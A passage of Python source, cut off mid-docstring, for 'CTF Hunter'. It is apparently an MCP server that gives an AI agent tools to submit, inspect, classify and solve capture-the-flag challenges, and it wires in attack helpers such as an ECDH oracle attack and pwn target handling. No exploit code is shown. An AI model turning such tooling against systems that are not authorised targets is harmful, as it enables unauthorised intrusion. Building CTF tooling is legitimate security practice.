"""MCP tool surface for CTF Hunter."""

from __future__ import annotations

import collections
import hashlib
import json
import logging
import os
import re
import shutil
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime
from pathlib import Path
from typing import Any

from .app import mcp
from . import __version__
from . import callbacks as callback_listeners
from .browser import BrowserError, BrowserRunner
from .classifier import classify, ensure_category
from .config import Settings
from .db import Database, new_id, utc_now
from .flags import (
    compile_flag_regex,
    decode_text,
    extract_clues,
    find_flags,
    scan_file,
    scan_text,
    strings_from_bytes,
)
from .integrations import routes as external_routes
from .integrations import status as integration_status
from . import keyforge as key_forge
from . import leads as lead_scan
from . import timeline as forensic_timeline
from . import forensics as artifact_forensics
from .knowledge import search as knowledge_search
from .knowledge import seed_techniques, sync_challenge
from .learning import learn_from_solve as learn_from_solve_record
from .models import SolveBudget
from .orchestrator import default_budget
from .planner import evidence_summary, strategy
from .pwn_ops import PwnError, normalize_target
from .documents import detect_document_format
from .ingestion import (
    clone_github_repository,
    github_ingestion_status as ingestion_status_report,
    ingest_document_path,
    ingest_folder,
    ingest_github_account,
    ingest_github_release_assets,
    ingest_repository,
    ingest_url,
    sanitize_text,
    split_github_folder_url,
)
from .ingestion import validate_playbook as validate_playbook_data
from .playbooks import (
    PlaybookError,
    PlaybookStore,
    challenge_conditions_hash,
    playbook_fingerprint,
    redact_flags,
)
from .sources import (
    add_source as add_source_record,
    list_sources as list_source_records,
    remove_source as remove_source_record,
    reprocess_source as reprocess_source_record,
    sync_sources as sync_source_records,
)
from .ecb_oracle import classify_service_response, parse_target, probe_endpoint
from .ecdh_oracle import run_attack as run_ecdh_attack
from .ecdh_oracle import run_tag_search as run_ecdh_tag_search
from .target_health import check_target
from .skills import Skill, SkillStore, run_skill as execute_skill
from .runtime import Runtime, get_runtime
from .solver import SolverError, SolverRunner
from .techniques import REGISTRY
from .techniques.base import TechniqueContext
from .techniques.pwn import cyclic_pattern
from .verification import (
    candidate_list,
    extract_service_acceptance,
    probe_ctfd,
    submit_ctfd,
    verify,
)
from .workspace import (
    create_workspace,
    detect_kind,
    file_report,
    import_attachments,
    load_challenge,
    relative_attachment_path,
    resolve_attachment,
    sha256_file,
)
from .writeup import write_report

LOG = logging.getLogger(__name__)
_PROCESS_STARTED_AT = time.time()


def _catalog_drift() -> dict[str, Any]:
    """Detect source edits newer than the running MCP process."""
    root = Path(__file__).resolve().parent
    newest = 0.0
    newest_path = ""
    try:
        for path in root.rglob("*.py"):
            mtime = path.stat().st_mtime
            if mtime > newest:
                newest = mtime
                newest_path = str(path)
    except OSError:
        pass
    return {
        "process_started_at": time.strftime(
            "%Y-%m-%dT%H:%M:%SZ", time.gmtime(_PROCESS_STARTED_AT)
        ),
        "newest_source_mtime": (
            time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(newest)) if newest else ""
        ),
        "newest_source": newest_path,
        "restart_required": bool(newest and newest > _PROCESS_STARTED_AT + 0.5),
        "hint": (
            "Source files changed after this process started. Restart the "
            "ctf-hunter MCP server before relying on the tool catalog."
            if newest and newest > _PROCESS_STARTED_AT + 0.5
            else "Running source matches the loaded tool catalog."
        ),
    }


def _error(code: str, message: str, hint: str = "") -> dict[str, Any]:
    return {"ok": False, "error": {"code": code, "message": message, "hint": hint}}


def _challenge(db: Database, challenge_id: str) -> dict:
    record = db.get_challenge(challenge_id)
    if not record:
        raise ValueError(f"challenge not found: {challenge_id}")
    return record


def _compact_run(run: dict) -> dict:
    return {
        "run_id": run.get("id", ""),
        "status": run.get("status", ""),
        "mode": run.get("mode", ""),
        "started_at": run.get("started_at", ""),
        "finished_at": run.get("finished_at", ""),
        "progress": run.get("progress_json", {}),
        "result": run.get("result_json", {}),
    }


def _validate_target(target: str) -> str:
    value = (target or "").strip()
    if not value:
        return ""
    # The challenge text often gives the literal connect command. Normalize
    # `ncat --ssl host port` (and friends) before the stricter pwn parser.
    if value.lower().startswith(("ncat ", "nc ", "netcat ")):
        parsed_connect = parse_target(value)
        if parsed_connect is not None:
            return parsed_connect.normalized
    try:
        return normalize_target(value)
    except PwnError as exc:
        raise ValueError(str(exc)) from exc


def _infer_flag_regex(description: str, hints: list[str] | None = None) -> str:
    """Infer a prefix regex from 'Flag Format: PREFIX{...}' in the prompt."""
    text = "\n".join([description or "", *(hints or [])])
    patterns = [
        r"(?i)flag\s*(?:format|regex|pattern)?\s*[:=]\s*[*_`\"']*\s*([A-Za-z][A-Za-z0-9_]{1,30})\s*\{",
        r"`([A-Za-z][A-Za-z0-9_]{1,30})\s*\{\.\.\.\}`",
    ]
    for pattern in patterns:
        match = re.search(pattern, text)
        if match:
            return re.escape(match.group(1)) + r"\{[^{}\r\n]{4,512}\}"
    return ""


def _record_candidates(
    db: Database,
    settings: Settings,
    challenge: dict,
    candidates: list[dict],
    *,
    decoys: set[str] | None = None,
) -> list[dict]:
    results = []
    decoy_values = decoys or set()
    for item in candidates:
        value = str(item.get("value", "")).strip()
        if not value:
            continue
        if value in decoy_values:
            db.add_finding(
                challenge["id"],
                kind="decoy_flag",
                value=value,
                source=str(item.get("source", "scan")),
                confidence=0.9,
                metadata={"reason": "Candidate skipped because it matches an embedded decoy claim."},
            )
            continue
        db.add_candidate(
            challenge["id"],
            value=value,
            source=str(item.get("source", "")),
            method=str(item.get("method", "scan")),
            confidence=float(item.get("confidence", 0.5)),
            evidence=[item],
        )
        results.append(verify(
            db, settings, challenge, value,
            source=str(item.get("source", "")),
            method=str(item.get("method", "scan")),
        ))
    return results


def _inspect(
    settings: Settings,
    db: Database,
    challenge: dict,
    *,
    max_files: int = 20,
    max_strings: int = 100,
) -> dict:
    attachments = db.list_attachments(challenge["id"])[:max_files]
    files = []
    candidates = []
    for attachment in attachments:
        path = relative_attachment_path(Path(challenge["workspace"]), attachment)
        if not path.is_file():
            continue
        digest = sha256_file(path)
        cache_key = f"file-report:{digest}:{max_strings}"
        cached = db.cache_get(cache_key)
        if cached:
            report = cached
            report["name"] = path.name
            report["path"] = str(path)
        else:
            report = file_report(path, max_strings=max_strings)
            db.cache_set(cache_key, report)
        files.append({
            "name": report["name"],
            "size": report["size"],
            "sha256": report["sha256"],
            "mime": report["mime"],
            "kind": report["kind"],
            "entropy": report["entropy"],
            "strings_sample": report["strings"][:30],
            "embedded_signatures": report["embedded_signatures"][:20],
            "archive": report.get("archive"),
        })
        db.add_finding(
            challenge["id"], kind="file", value=path.name,
            source=f"attachment:{path.name}", confidence=0.8,
            metadata={key: report[key] for key in ("size", "sha256", "mime", "kind", "entropy", "embedded_signatures")},
        )
        candidates.extend(scan_file(
            path,
            flag_regex=challenge.get("flag_regex", ""),
            source=f"attachment:{path.name}",
            extra_patterns=settings.flag_patterns_list,
        ))
    decoys = _scan_attachment_decoys(db, challenge)
    decoy_values = _decoy_values(db, challenge["id"])
    verifications = _record_candidates(
        db, settings, challenge, candidates, decoys=decoy_values
    )
    return {
        "files": files,
        "candidates": candidates,
        "verifications": verifications,
        "decoys": decoys,
    }


def _allowed_read_path(settings: Settings, raw: str | Path) -> Path:
    """Resolve a read-only analysis path under the workspace or import roots."""
    path = Path(raw).expanduser().resolve()
    if not path.exists():
        raise ValueError(f"path not found: {path}")
    roots = [settings.workspace.resolve(), settings.challenges_dir.resolve()]
    roots.extend(root.resolve() for root in settings.import_root_paths)
    for root in roots:
        try:
            path.relative_to(root)
            return path
        except ValueError:
            continue
    allowed = ", ".join(str(root) for root in roots)
    raise ValueError(f"path is outside the allowed analysis roots ({allowed}): {path}")


def _workspace_files(challenge: dict, *, max_files: int = 200) -> list[Path]:
    workspace = Path(challenge["workspace"])
    files = [path for path in workspace.rglob("*") if path.is_file()]
    priority = {
        ".json": 0, ".jsonl": 0, ".log": 1, ".txt": 2, ".md": 2,
        ".html": 3, ".htm": 3, ".jpg": 4, ".jpeg": 4, ".png": 4,
    }
    files.sort(key=lambda path: (priority.get(path.suffix.lower(), 5), path.stat().st_size, str(path)))
    return files[:max_files]


def _collect_analysis_paths(
    settings: Settings,
    challenge: dict,
    extra_paths: list[str] | None = None,
    *,
    max_files: int = 120,
    recursive: bool = False,
) -> list[Path]:
    paths = _workspace_files(challenge, max_files=max_files)
    for raw in extra_paths or []:
        resolved = _allowed_read_path(settings, raw)
        if resolved.is_dir():
            iterator = resolved.rglob("*") if recursive else resolved.iterdir()
            for child in iterator:
                if child.is_file():
                    paths.append(child)
        else:
            paths.append(resolved)
    unique: list[Path] = []
    seen: set[str] = set()
    for path in paths:
        key = str(path.resolve())
        if key in seen:
            continue
        seen.add(key)
        unique.append(path)
    return unique[:max_files]


def _store_decoys(db: Database, challenge_id: str, decoys: list[dict]) -> list[dict]:
    stored: list[dict] = []
    for record in decoys:
        value = str(record.get("value") or "").strip()
        if not value:
            continue
        db.add_finding(
            challenge_id,
            kind="decoy",
            value=value,
            source=str(record.get("source") or "decoy_scan"),
            confidence=0.85,
            metadata={
                "reason": record.get("reason", ""),
                "line": record.get("line", "")[:1000],
                "flags": record.get("flags", []),
                "severity": record.get("severity", "medium"),
                "trusted": False,
            },
        )
        for flag in record.get("flags", []) or []:
            db.add_finding(
                challenge_id,
                kind="decoy_flag",
                value=str(flag),
                source=str(record.get("source") or "decoy_scan"),
                confidence=0.9,
                metadata={"reason": record.get("reason", ""), "trusted": False},
            )
        stored.append(record)
    return stored


def _store_leads(db: Database, challenge_id: str, leads: list[dict]) -> None:
    for lead in leads:
        db.add_finding(
            challenge_id,
            kind="lead",
            value=str(lead.get("name") or lead.get("path") or ""),
            source=str(lead.get("path") or "lead_scan"),
            confidence=0.45,
            metadata={
                "path": lead.get("path", ""),
                "sha256": lead.get("sha256", ""),
                "score": lead.get("score", 0),
                "flags": lead.get("flags", []),
                "excerpt": str(lead.get("excerpt", ""))[:1200],
                "trusted": False,
                "warning": lead.get("warning", ""),
            },
        )
        for flag in lead.get("flags", []) or []:
            db.add_finding(
                challenge_id,
                kind="lead_candidate",
                value=str(flag),
                source=str(lead.get("path") or "lead_scan"),
                confidence=0.4,
                metadata={"trusted": False, "warning": "Lead candidate; verify against artifacts."},
            )
        _store_decoys(db, challenge_id, lead.get("decoys", []) or [])


def _scan_attachment_decoys(db: Database, challenge: dict) -> list[dict]:
    decoys: list[dict] = []
    for attachment in db.list_attachments(challenge["id"])[:50]:
        path = Path(attachment["stored_path"])
        if not path.is_absolute():
            path = Path(challenge["workspace"]) / path
        if not path.is_file() or path.stat().st_size > 4 * 1024 * 1024:
            continue
        if path.suffix.lower() not in {
            ".json", ".jsonl", ".html", ".htm", ".txt", ".md", ".log",
            ".xml", ".csv", ".yaml", ".yml",
        } and str(attachment.get("kind", "")).lower() != "text":
            continue
        try:
            text = path.read_bytes().decode("utf-8", errors="replace")
        except OSError:
            continue
        decoys.extend(lead_scan.extract_decoys(text, source=f"attachment:{attachment['name']}"))
    return _store_decoys(db, challenge["id"], decoys)


def _decoy_values(db: Database, challenge_id: str) -> set[str]:
    values: set[str] = set()
    for kind in ("decoy", "decoy_flag"):
        for finding in db.list_findings(challenge_id, kind=kind, limit=1000):
            values.add(str(finding.get("value", "")))
            metadata = finding.get("metadata_json") or {}
            if isinstance(metadata, dict):
                for flag in metadata.get("flags", []) or []:
                    values.add(str(flag))
    return values


def _timeline_for_challenge(
    runtime: Runtime,
    challenge: dict,
    *,
    paths: list[str] | None = None,
    max_files: int = 120,
) -> dict:
    analysis_paths = _collect_analysis_paths(
        runtime.settings, challenge, paths, max_files=max_files, recursive=True
    )
    result = forensic_timeline.reconstruct(
        analysis_paths, challenge_name=challenge.get("name", "")
    )
    db = runtime.db
    if result.get("likely_leaker"):
        db.add_finding(
            challenge["id"],
            kind="timeline_leak_candidate",
            value=str(result["likely_leaker"]),
            source="timeline",
            confidence=0.8,
            metadata={
                "likely_event_time": result.get("likely_event_time", ""),
                "primary_event": result.get("primary_event"),
                "suspects": result.get("suspects", [])[:10],
            },
        )
    for suspect in result.get("suspects", [])[:20]:
        db.add_finding(
            challenge["id"],
            kind="timeline_suspect",
            value=str(suspect.get("handle", "")),
            source="timeline",
            confidence=float(suspect.get("confidence", 0.5)),
            metadata=suspect,
        )
    db.add_finding(
        challenge["id"],
        kind="timeline_summary",
        value=(
            f"{result.get('event_count', 0)} events; "
            f"likely leaker={result.get('likely_leaker', '') or 'unknown'}; "
            f"event_time={result.get('likely_event_time', '') or 'unknown'}"
        ),
        source="timeline",
        confidence=0.7,
        metadata={
            "sources": result.get("sources", []),
            "warnings": result.get("warnings", []),
            "identity_count": len(result.get("identities", [])),
            "suspect_count": len(result.get("suspects", [])),
        },
    )
    if result.get("likely_leaker") and result.get("likely_event_time"):
        preview = key_forge.identity_time_materials(
            str(result["likely_leaker"]),
            result["likely_event_time"],
            extra_tokens=[challenge.get("name", "")],
            max_materials=500,
        )
        result["key_material_preview"] = [item["material"] for item in preview[:40]]
    else:
        result["key_material_preview"] = []
    result["events"] = result.get("events", [])[:400]
    return result


def _require(runtime: Runtime, challenge_id: str) -> dict:
    return _challenge(runtime.db, challenge_id)


# ================================================================ status
@mcp.tool()
def _skill_status(settings: Any) -> dict[str, Any]:
    """Internal skill-store summary: active/total skills, runs, and failing ids."""
    try:
        from .skills import SkillStore

        store = SkillStore(settings)
        active = store.active_documents()
        stats = store.stats_map()
        with store.store._connect() as conn:
            total = conn.execute(
                "SELECT COUNT(*) FROM documents WHERE kind = 'skill'"
            ).fetchone()[0]
        runs = sum(item["runs"] for item in stats.values())
        failing = [
            skill_id
            for skill_id, item in stats.items()
            if item["failures"] >= 3 and item["ok_runs"] == 0
        ]
        return {
            "active": len(active),
            "total": int(total),
            "runs": runs,
            "failing": sorted(failing)[:20],
        }
    except Exception as exc:  # noqa: BLE001 - status must not break
        return {"error": f"{type(exc).__name__}: {exc}"}


@mcp.tool()
def get_server_status() -> dict[str, Any]:
    """Return server health, database location, and active autonomous runs.

    Use this first to confirm the server is alive and to see whether a solve is
    already running.
    """
    runtime = get_runtime()
    tool_status = runtime.settings.tool_status()
    available_tools = sorted(name for name, path in tool_status.items() if path)
    missing_tools = sorted(name for name, path in tool_status.items() if not path)
    from .analyzer_sandbox import analyzer_stats, sandbox_available
    from .tool_catalog import (
        DEFERRED_GATEWAY_TOOL,
        DEFERRED_TOOLS,
        DEPRECATED_TOOL_ALIASES,
        HYGIENE_STATE,
    )

    return {
        "ok": True,
        "server": "ctf-hunter",
        "version": __version__,
        "database": str(runtime.settings.db_path),
        "workspace": str(runtime.settings.workspace),
        "challenge_count": len(runtime.db.list_challenges(limit=500)),
        "active_runs": runtime.manager.active_threads(),
        "techniques": len(REGISTRY),
        "catalog": _catalog_drift(),
        "tool_catalog": {
            "registered": len(mcp._tool_manager.list_tools()),
            "deprecated_aliases": DEPRECATED_TOOL_ALIASES,
            "hidden": HYGIENE_STATE.get("hidden", []),
            "profile": HYGIENE_STATE.get("profile", "full"),
            "search_tool": "search_tool_catalog",
            "deferred_count": len(DEFERRED_TOOLS),
            "invoke_deferred": DEFERRED_GATEWAY_TOOL if DEFERRED_TOOLS else "",
        },
        "skills": _skill_status(runtime.settings),
        "tool_health": {
            "available_count": len(available_tools),
            "missing_count": len(missing_tools),
            "available": available_tools,
            "missing": missing_tools,
        },
        "specialists": {
            "configured": len(runtime.specialists.specs),
            "servers": runtime.specialists.status()["servers"],
            "profile": runtime.specialists.profile_status(),
        },
        "investigation": {
            "enabled": runtime.settings.investigation_enabled,
            "max_depth": runtime.settings.investigation_max_depth,
            "max_artifacts": runtime.settings.investigation_max_artifacts,
            "extra_flag_patterns": len(runtime.settings.flag_patterns_list),
        },
        "isolation": {
            "analyzer": sandbox_available(runtime.settings),
            "analyzer_execution": analyzer_stats(),
            "solver_image": runtime.settings.solver_image,
            "browser_image": runtime.settings.browser_image,
        },
        "features": {
            "autonomous_background_solve": True,
            "parallel_recon": True,
            "investigation_graph": True,
            "hypothesis_tracking": True,
            "fragment_reconstruction": True,
            "checkpoint_resume": True,
            "failure_analysis": True,
            "skill_manager": True,
            "tool_capabilities": True,
            "resource_adaptive_budget": True,
            "model_routing": bool(runtime.settings.model_routing_enabled),
            "model_profiles_configured": bool(
                runtime.settings.model_profiles_file
                and Path(runtime.settings.model_profiles_file).is_file()
            ),
            "metadata_filtered_retrieval": True,
            "evaluation_engine": True,
            "analyzer_sandbox": True,
            "stage_state": True,
            "flag_verification": "local evidence + optional CTFd",
            "neo4j": bool(runtime.settings.neo4j_uri),
            "network_opt_in": True,
            "execution_opt_in": True,
            "writeups": True,
            "failure_records": "challenge-scoped dead ends",
            "pwn_sessions": True,
            "ecdh_confirmation_oracle": True,
            "confirmation_tag_search": True,
            "target_health": True,
            "service_classify": True,
            "external_lead_search": True,
            "service_auto_acceptance": True,
            "remote_libc_resolution": True,
            "libc_matrix": True,
            "headless_decompile": True,
            "timeline_attribution": True,
            "key_forge_ledger": True,
            "lead_and_decoy_scan": True,
            "platform_guard": True,
            "geolocation": {
                "exif": True,
                "ocr": bool(shutil.which("tesseract")),
                "overpass": True,
                "tile_providers": ["esri", "osm", "carto", "opentopo"],
                "reverse_image_keys": bool(
                    os.environ.get("GOOGLE_VISION_API_KEY") or os.environ.get("BING_SEARCH_KEY")
                ),
                "streetview_key": bool(os.environ.get("GOOGLE_MAPS_API_KEY")),
                "mapillary_key": bool(os.environ.get("MAPILLARY_TOKEN")),
                "vlm": bool(os.environ.get("VLM_API_KEY") or os.environ.get("OLLAMA_HOST")),
            },
        },
        "safety": {
            "network_default": runtime.settings.allow_network,
            "execution_default": runtime.settings.enable_execution,
            "ctfd_auto_submit": runtime.settings.ctfd_auto_submit,
        },
        "next": "submit_challenge -> analyze_challenge -> start_autonomous_solve",
    }


@mcp.tool()
def search_tool_catalog(query: str = "", limit: int = 40) -> dict[str, Any]:
    """Search the live MCP tool catalog by name or description.

    Use this instead of guessing tool names. Returns compact summaries,
    deprecation flags, and ``replaced_by`` for aliases. Under
    ``CTF_HUNTER_TOOL_PROFILE=deferred`` the long tail is hidden from the
    initial tool list but still searchable here and callable through
    ``call_deferred_tool``. With no query it lists the whole catalog (bounded
    by ``limit``).
    """
    from .tool_catalog import (
        DEFERRED_GATEWAY_TOOL,
        DEFERRED_TOOLS,
        DEPRECATED_TOOL_ALIASES,
        catalog_entries,
    )

    entries = catalog_entries()
    q = (query or "").strip().lower()
    if q:
        scored: list[tuple[int, dict[str, Any]]] = []
        for entry in entries:
            name = entry["name"].lower()
            description = (entry["description"] or "").lower()
            score = 0
            if name == q:
                score = 200
            elif q in name:
                score = 100 - len(name)
            else:
                for token in q.split():
                    if token in name:
                        score += 20
                    if token in description:
                        score += 3
            if score:
                scored.append((score, entry))
        scored.sort(key=lambda item: (-item[0], item[1]["name"]))
        matched = [entry for _score, entry in scored]
    else:
        matched = entries
    return {
        "ok": True,
        "total": len(entries),
        "matched": len(matched),
        "tools": matched[: max(1, min(int(limit), 200))],
        "deprecated_aliases": DEPRECATED_TOOL_ALIASES,
        "deferred_count": len(DEFERRED_TOOLS),
        "invoke_with": DEFERRED_GATEWAY_TOOL if DEFERRED_TOOLS else "",
    }


@mcp.tool()
def call_deferred_tool(
    name: str,
    arguments: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Invoke a tool that was deferred by ``CTF_HUNTER_TOOL_PROFILE=deferred``.

    Search the full catalog with ``search_tool_catalog`` first; entries with
    ``deferred: true`` are removed from the advertised MCP tool list to keep
    context small and are invoked through this gateway with their normal
    keyword arguments.
    """
    from .tool_catalog import DEFERRED_GATEWAY_TOOL, DEFERRED_TOOLS, deferred_tool

    clean = (name or "").strip()
    if not clean:
        return {
            "ok": False,
            "error": "name is required",
            "hint": "Use search_tool_catalog to find a tool name.",
            "deferred_count": len(DEFERRED_TOOLS),
        }
    tool = deferred_tool(clean)
    if tool is None:
        return {
            "ok": False,
            "error": f"tool is not deferred: {clean}",
            "hint": (
                f"Call {clean} directly if it is in the visible tool list, or "
                "search_tool_catalog for a deferred tool."
            ),
            "deferred_count": len(DEFERRED_TOOLS),
            "gateway": DEFERRED_GATEWAY_TOOL,
        }
    args = dict(arguments or {})
    try:
        import inspect

        inspect.signature(tool.fn).bind(**args)
        validated = tool.fn_metadata.validate_arguments(args)
        result = tool.fn(**validated)
    except Exception as exc:  # noqa: BLE001 - return a model-readable error
        return {
            "ok": False,
            "tool": clean,
            "error": f"{type(exc).__name__}: {exc}",
            "arguments": args,
        }
    if isinstance(result, dict):
        return result
    return {"ok": True, "tool": clean, "result": result}


@mcp.tool()
def integrations_status() -> dict[str, Any]:
    """Report which external MCPs, local binaries, and services are really available.

    This probes localhost services and installed binaries. It never claims an
    unavailable integration works.
    """
    runtime = get_runtime()
    return {"ok": True, **integration_status(runtime.settings, runtime.db)}


@mcp.tool()
def route_external_mcp(category: str = "misc", signals: list[str] | None = None) -> dict[str, Any]:
    """Return the recommended specialist MCPs and exact next actions for a category.

    Use this when local techniques are insufficient, then execute the action in
    the corresponding MCP server and record the result with `record_finding` or
    `analyze_tool_results`.
    """
    return {"ok": True, "category": category, "routes": external_routes(category, signals or [])}


# ================================================================ challenges
@mcp.tool()
def submit_challenge(
    name: str,
    description: str = "",
    category: str = "auto",
    flag_regex: str = "",
    target: str = "",
    source_url: str = "",
    platform_id: str = "",
    hints: list[str] | None = None,
    files: list[str] | None = None,
    scan_leads: bool = True,
) -> dict[str, Any]:
    """Create a challenge workspace, copy attachments, and persist metadata.

    Args:
        name: Challenge name.
        description: Full prompt/description text.
        category: auto or one of crypto, forensics, stego, web, reverse, pwn,
            osint, misc, active-directory.
        flag_regex: Optional custom regex, e.g. r"flag\\{[a-z0-9_]+\\}".
        target: Optional authorized target: http(s) URL, tcp://host:port,
            ssl://host:port, or bare host:port for pwn/network services.
        source_url: Optional CTF platform/challenge URL (reference only).
        platform_id: Optional numeric CTFd challenge ID for verification.
        hints: Optional hint strings.
        files: Local paths to attachments. They must be under the workspace,
            Downloads, Desktop, or /mnt/hgfs/CTF.
        scan_leads: Also scan the attachment source folders for write-ups,
            solution notes, READMEs, and manifests. Leads are stored as
            untrusted findings and never auto-submitted.

    Files are copied, hashed, and never executed.
    """
    runtime = get_runtime()
    settings, db = runtime.settings, runtime.db
    try:
        clean_name = (name or "").strip()
        if not clean_name or len(clean_name) > 200:
            raise ValueError("name must be 1-200 characters")
        if category and category != "auto":
            category = ensure_category(category)
        if flag_regex:
            compile_flag_regex(flag_regex)
        target = _validate_target(target)
        hint_list = [str(item)[:2000] for item in (hints or [])][:50]
        if not flag_regex:
            inferred = _infer_flag_regex(description, hint_list)
            if inferred:
                compile_flag_regex(inferred)
                flag_regex = inferred
        challenge_id = new_id("ch")
        workspace = create_workspace(settings, db, challenge_id=challenge_id, name=clean_name)
        try:
            record = db.create_challenge(
                name=clean_name,
                description=(description or "")[:100_000],
                category=category or "auto",
                flag_regex=flag_regex or "",
                target=target,
                source_url=(source_url or "")[:2000],
                platform_id=(platform_id or "").strip(),
                hints=hint_list,
                workspace=workspace,
                challenge_id=challenge_id,
            )
            imported = import_attachments(settings, db, challenge_id, workspace, files or [])
            leads: list[dict] = []
            if scan_leads and files:
                parents: list[str] = []
                for raw in files:
                    try:
                        parent = _allowed_read_path(settings, Path(raw).expanduser().resolve().parent)
                    except (ValueError, OSError):
                        continue
                    if parent.is_dir() and str(parent) not in parents:
                        parents.append(str(parent))
                if parents:
                    try:
                        leads = lead_scan.discover_leads(
                            parents, challenge_name=clean_name, max_files=100
                        )
                        _store_leads(db, challenge_id, leads)
                    except Exception:  # noqa: BLE001 - lead scan must not fail submission
                        LOG.exception("lead scan failed")
        except Exception:
            db.delete_challenge(challenge_id)
            shutil.rmtree(workspace, ignore_errors=True)
            raise
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "challenge": record,
            "attachments": imported,
            "count": len(imported),
            "leads": leads,
            "next": "analyze_challenge or generate_solving_strategy",
        }
    except Exception as exc:
        LOG.exception("submit_challenge failed")
        return _error(
            "submit_failed",
            str(exc),
            "Check the file paths, flag regex, and target format "
            "(http(s)://, tcp://host:port, ssl://host:port, or host:port).",
        )


@mcp.tool()
def list_challenges(limit: int = 50) -> dict[str, Any]:
    """List recent challenge sessions."""
    runtime = get_runtime()
    if not 1 <= limit <= 500:
        return _error("invalid_limit", "limit must be 1-500.")
    items = runtime.db.list_challenges(limit=limit)
    return {
        "ok": True,
        "count": len(items),
        "challenges": [
            {
                "id": item["id"], "name": item["name"], "category": item["category"],
                "status": item["status"], "created_at": item["created_at"],
                "attachment_count": len(runtime.db.list_attachments(item["id"])),
            }
            for item in items
        ],
    }


@mcp.tool()
def get_challenge(challenge_id: str) -> dict[str, Any]:
    """Show one challenge with attachments, classification, and latest run."""
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        attachments = runtime.db.list_attachments(challenge_id)
        classification = runtime.db.latest_classification(challenge_id)
        runs = runtime.db.list_runs(challenge_id, limit=3)
        return {
            "ok": True,
            "challenge": challenge,
            "attachments": attachments,
            "classification": classification,
            "runs": [_compact_run(run) for run in runs],
            "candidates": candidate_list(runtime.db, challenge_id),
        }
    except Exception as exc:
        LOG.exception("get_challenge failed")
        return _error("not_found", str(exc))


@mcp.tool()
def delete_challenge(challenge_id: str) -> dict[str, Any]:
    """Delete a challenge, its records, and its workspace."""
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        if runtime.db.active_run(challenge_id):
            return _error("solve_in_progress", "Stop the active solve before deleting this challenge.")
        workspace = Path(challenge["workspace"]).resolve()
        challenges_root = runtime.settings.challenges_dir.resolve()
        try:
            workspace.relative_to(challenges_root)
            safe = True
        except ValueError:
            safe = False
        runtime.db.delete_challenge(challenge_id)
        if safe:
            shutil.rmtree(workspace, ignore_errors=True)
        return {"ok": True, "challenge_id": challenge_id, "workspace_removed": safe}
    except Exception as exc:
        return _error("delete_failed", str(exc))


@mcp.tool()
def set_challenge_platform_id(challenge_id: str, platform_id: str) -> dict[str, Any]:
    """Attach or change the numeric CTFd challenge ID used for verification."""
    runtime = get_runtime()
    try:
        _challenge(runtime.db, challenge_id)
        value = (platform_id or "").strip()
        if value and not value.isdigit():
            return _error("invalid_platform_id", "platform_id must be numeric.")
        runtime.db.set_challenge_platform_id(challenge_id, value)
        return {"ok": True, "challenge_id": challenge_id, "platform_id": value}
    except Exception as exc:
        return _error("platform_id_failed", str(exc))


@mcp.tool()
def set_challenge_category(challenge_id: str, category: str) -> dict[str, Any]:
    """Correct a challenge category and invalidate the active plan by reclassifying."""
    runtime = get_runtime()
    try:
        _challenge(runtime.db, challenge_id)
        normalized = ensure_category(category)
        runtime.db.set_challenge_category(challenge_id, normalized)
        return {"ok": True, "challenge_id": challenge_id, "category": normalized}
    except Exception as exc:
        return _error("category_failed", str(exc))


# ================================================================ analysis
@mcp.tool()
def inspect_challenge_files(
    challenge_id: str,
    max_files: int = 20,
    max_strings: int = 100,
) -> dict[str, Any]:
    """Inspect attachments without executing them and record flag candidates.

    Returns hashes, MIME/kind, entropy, strings, embedded signatures, archive
    listings, and candidate flags. This is safe when shell execution is off.
    """
    runtime = get_runtime()
    try:
        if not 1 <= max_files <= 100:
            return _error("invalid_limit", "max_files must be 1-100.")
        if not 0 <= max_strings <= 500:
            return _error("invalid_limit", "max_strings must be 0-500.")
        challenge = _challenge(runtime.db, challenge_id)
        result = _inspect(runtime.settings, runtime.db, challenge, max_files=max_files, max_strings=max_strings)
        return {"ok": True, "challenge_id": challenge_id, **result}
    except Exception as exc:
        LOG.exception("inspect_challenge_files failed")
        return _error("inspect_failed", str(exc))


@mcp.tool()
def inspect_challenge_file(challenge_id: str, relative_path: str) -> dict[str, Any]:
    """Inspect one attachment path inside the challenge workspace."""
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        path = resolve_attachment(challenge, relative_path)
        report = file_report(path)
        candidates = _record_candidates(
            runtime.db, runtime.settings, challenge,
            scan_file(
                path,
                flag_regex=challenge.get("flag_regex", ""),
                source=f"attachment:{path.name}",
                extra_patterns=runtime.settings.flag_patterns_list,
            ),
        )
        return {"ok": True, "challenge_id": challenge_id, "analysis": report, "verifications": candidates}
    except Exception as exc:
        LOG.exception("inspect_challenge_file failed")
        return _error("inspect_failed", str(exc))


@mcp.tool()
def classify_challenge(challenge_id: str, refresh: bool = False) -> dict[str, Any]:
    """Classify a challenge into primary/secondary categories with evidence signals."""
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        existing = runtime.db.latest_classification(challenge_id)
        if existing and not refresh:
            return {"ok": True, "challenge_id": challenge_id, "classification": existing, "cached": True}
        attachments = runtime.db.list_attachments(challenge_id)
        hints = []
        try:
            hints = json.loads(challenge.get("hints_json") or "[]")
        except json.JSONDecodeError:
            pass
        result = classify(
            description=challenge.get("description", ""),
            hints=hints,
            attachments=attachments,
            requested=challenge.get("category", "auto"),
        )
        runtime.db.save_classification(challenge_id, result)
        return {"ok": True, "challenge_id": challenge_id, "classification": result, "cached": False}
    except Exception as exc:
        LOG.exception("classify_challenge failed")
        return _error("classification_failed", str(exc))


@mcp.tool()
def analyze_challenge(
    challenge_id: str,
    refresh: bool = False,
    paths: list[str] | None = None,
    include_timeline: bool = True,
    include_leads: bool = True,
    include_pcap: bool = True,
) -> dict[str, Any]:
    """Inventory files, classify, scan local leads/decoys, and build a timeline.

    This is the fast, non-blocking analysis step. It does not run the
    autonomous engine; call `start_autonomous_solve` for execution.

    Args:
        challenge_id: Challenge to analyze.
        refresh: Re-run classification.
        paths: Extra read-only folders/files to scan for leads and timeline
            evidence (for example the folder containing the original archive).
        include_timeline: Normalize timestamps and build the identity graph.
        include_leads: Scan for write-ups, solution notes, and READMEs.
        include_pcap: Export HTTP objects and cluster DNS labels for the first
